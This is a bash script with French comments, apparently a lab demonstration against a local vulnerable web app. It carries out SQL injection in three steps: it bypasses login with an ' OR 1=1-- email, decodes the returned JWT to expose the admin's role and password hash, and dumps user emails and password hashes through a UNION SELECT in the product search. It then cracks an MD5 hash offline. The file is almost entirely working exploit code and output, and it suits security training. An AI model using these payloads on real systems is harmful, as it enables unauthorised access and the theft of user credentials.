#!/bin/bash
# 05 — injection SQL : contournement du login, extraction de la base.
set -uo pipefail
B=http://127.0.0.1:3000
TMP=$(mktemp -d)

echo "=== 1. Contournement d’authentification ==="
jq -n --arg e "' OR 1=1--" --arg p x '{email:$e,password:$p}' > "$TMP/login.json"
code=$(curl -s -o "$TMP/login-resp.json" -w '%{http_code}' \
    -H 'Content-Type: application/json' --data @"$TMP/login.json" "$B/rest/user/login")
printf '  POST /rest/user/login · email « %s »\n' "' OR 1=1--"
printf '  HTTP %s\n' "$code"
TOKEN=$(jq -r '.authentication.token // empty' "$TMP/login-resp.json")
python3 - "$TOKEN" <<'PY' | sed 's/^/  JWT : /'
import base64, json, sys
s = sys.argv[1].split('.')[1]
s += '=' * (-len(s) % 4)
d = json.loads(base64.urlsafe_b64decode(s))['data']
d['password'] = d['password'][:8] + '…'
print(json.dumps({k: d[k] for k in ('id', 'email', 'role', 'password')}, ensure_ascii=False))
PY

echo
echo "=== 2. Extraction de la base par la recherche ==="
normal=$(curl -s -G --data-urlencode 'q=zeste' "$B/rest/products/search" | jq '.data | length')
payload="a')) UNION SELECT id,email,password,4,5,6,7,8,9,10 FROM Users--"
printf '  recherche « zeste » : %s résultat(s)\n' "$normal"
printf '  recherche injectée  : %s\n' "$payload"
curl -s -G --data-urlencode "q=$payload" "$B/rest/products/search" > "$TMP/union.json"
printf '  lignes renvoyées    : %s\n' "$(jq '.data | length' "$TMP/union.json")"
jq -r '.data[:5][] | "  \(.name)  \(.description[0:8])…"' "$TMP/union.json"

echo
echo "=== 3. Empreinte des mots de passe ==="
HASH=$(printf 'admin123' | md5sum | cut -d' ' -f1)
LU=$(jq -r '.data[0].description' "$TMP/union.json")
printf '  md5(« admin123 »)       : %s…\n' "${HASH:0:8}"
printf '  hash lu pour admin     : %s…\n' "${LU:0:8}"
[ "$HASH" = "$LU" ] && echo '  identiques : mot de passe retrouvé hors ligne' \
                    || echo '  différents'

rm -rf "$TMP"
